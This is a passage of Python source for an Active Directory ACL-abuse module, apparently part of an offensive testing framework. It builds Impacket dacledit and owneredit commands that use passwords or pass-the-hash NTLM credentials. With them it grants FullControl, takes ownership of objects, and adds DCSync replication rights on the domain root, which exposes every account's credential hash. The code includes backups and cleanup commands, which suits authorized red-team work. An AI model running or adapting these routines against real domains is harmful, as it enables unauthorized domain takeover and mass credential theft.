        stdout, stderr, rc = await self._exec(session, cmd)
        if rc == 0 or "success" in stdout.lower() or "added" in stdout.lower():
            self._added_ace = f"FullControl for {username}"
            return {
                "success": True,
                "message": (
                    f"Granted FullControl to {domain}\\{username} on {target_dn}"
                ),
                "cleanup_cmd": (
                    f"dacledit.py -action restore -target '{target_dn}' "
                    f"-file /tmp/dacl_backup.bin"
                ),
            }
        return {
            "success": False,
            "message": f"DACL modification failed: {stderr or stdout}",
        }

    async def _exploit_take_ownership(
        self, session: Any, rhost: str, domain: str,
        username: str, password: str | None, ntlm_hash: str | None,
        target_dn: str,
    ) -> dict[str, Any]:
        """Take ownership of the target object via WriteOwner."""
        # Read current owner first
        read_cmd = self._build_impacket_cmd(
            "owneredit.py", rhost, domain, username, password, ntlm_hash,
            extra=f"-action read -target '{target_dn}'",
        )
        stdout, _, _ = await self._exec(session, read_cmd)
        # Try to parse current owner
        for line in stdout.splitlines():
            if "owner" in line.lower():
                self._original_owner = line.split(":")[-1].strip()
                break

        # Set new owner
        cmd = self._build_impacket_cmd(
            "owneredit.py", rhost, domain, username, password, ntlm_hash,
            extra=f"-action write -target '{target_dn}' -owner '{username}'",
        )
        stdout, stderr, rc = await self._exec(session, cmd)
        if rc == 0 or "success" in stdout.lower():
            return {
                "success": True,
                "message": (
                    f"Took ownership of {target_dn} "
                    f"(previous owner: {self._original_owner or 'unknown'})"
                ),
                "cleanup_cmd": (
                    f"owneredit.py -action write -target '{target_dn}' "
                    f"-owner '{self._original_owner}'"
                ),
            }
        return {
            "success": False,
            "message": f"Ownership takeover failed: {stderr or stdout}",
        }

    async def _exploit_add_dcsync(
        self, session: Any, rhost: str, domain: str,
        username: str, password: str | None, ntlm_hash: str | None,
        target_dn: str,
    ) -> dict[str, Any]:
        """Grant DCSync replication rights on the domain root."""
        domain_dn = self._domain_to_base_dn(domain)

        # Backup current DACL
        backup_cmd = self._build_impacket_cmd(
            "dacledit.py", rhost, domain, username, password, ntlm_hash,
            extra=f"-action backup -target '{domain_dn}' -file /tmp/dacl_dcsync_backup.bin",
        )
        await self._exec(session, backup_cmd)
        self._original_dacl = "/tmp/dacl_dcsync_backup.bin"

        # Add DCSync rights (DS-Replication-Get-Changes + Get-Changes-All)
        cmd = self._build_impacket_cmd(
            "dacledit.py", rhost, domain, username, password, ntlm_hash,
            extra=(
                f"-action write -target '{domain_dn}' "
                f"-principal '{username}' -rights DCSync"
            ),
        )
        stdout, stderr, rc = await self._exec(session, cmd)
        if rc == 0 or "success" in stdout.lower() or "added" in stdout.lower():
            self._added_ace = f"DCSync for {username}"
            return {
                "success": True,
                "message": (
                    f"Granted DCSync replication rights to {domain}\\{username} "
                    f"on {domain_dn}"
                ),
                "cleanup_cmd": (
                    f"dacledit.py -action restore -target '{domain_dn}' "
                    f"-file /tmp/dacl_dcsync_backup.bin"
                ),
            }
        return {
            "success": False,
            "message": f"DCSync rights assignment failed: {stderr or stdout}",
        }

    # ======================================================================
    # Internal helpers -- utility
    # ======================================================================

    def _build_impacket_cmd(
        self,
        tool: str,
        rhost: str,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        extra: str = "",
    ) -> str:
        """Build an Impacket tool command string.

        All user-supplied values are sanitized via
        ``sanitize_command_arg()`` to prevent command injection.
        """
        safe_domain = sanitize_command_arg(domain)
        safe_username = sanitize_command_arg(username)
        safe_rhost = sanitize_command_arg(rhost)

        auth = f"{safe_domain}/{safe_username}"
        if password:
            safe_password = sanitize_command_arg(password)
            auth += f":{safe_password}"

        parts = [tool, auth, f"-dc-ip {safe_rhost}"]

        if ntlm_hash:
            safe_hash = sanitize_command_arg(ntlm_hash)
            parts.append(f"-hashes {self._normalize_ntlm_hash(safe_hash)}")

        if extra:
            parts.append(extra)

        return " ".join(parts)

    @staticmethod
    def _normalize_ntlm_hash(ntlm_hash: str) -> str:
        """Ensure the NTLM hash is in ``LM:NT`` format."""
        if ":" in ntlm_hash:
            return ntlm_hash
        if len(ntlm_hash) == 32:
            return f"aad3b435b51404eeaad3b435b51404ee:{ntlm_hash}"
        return ntlm_hash

    @staticmethod
    def _domain_to_base_dn(domain: str) -> str:
        """Convert ``corp.local`` to ``DC=corp,DC=local``."""
        return ",".join(f"DC={part}" for part in domain.split("."))

    @staticmethod
    def _build_auth_string(
        domain: str, username: str, password: str | None, ntlm_hash: str | None,
    ) -> str:
        """Build an authentication descriptor string for logging."""
        if password:
            return f"{domain}\\{username}:***"
        if ntlm_hash:
            return f"{domain}\\{username}:<NTLM>"
        return f"{domain}\\{username}:<NO_CRED>"

    @staticmethod
    def _extract_cn(dn: str) -> str:
        """Extract the Common Name from a Distinguished Name."""
        match = re.match(r"CN=([^,]+)", dn, re.IGNORECASE)
        return match.group(1) if match else dn


# Convenience alias for consistent PascalCase naming
AclAbuseModule = ACLAbuseModule
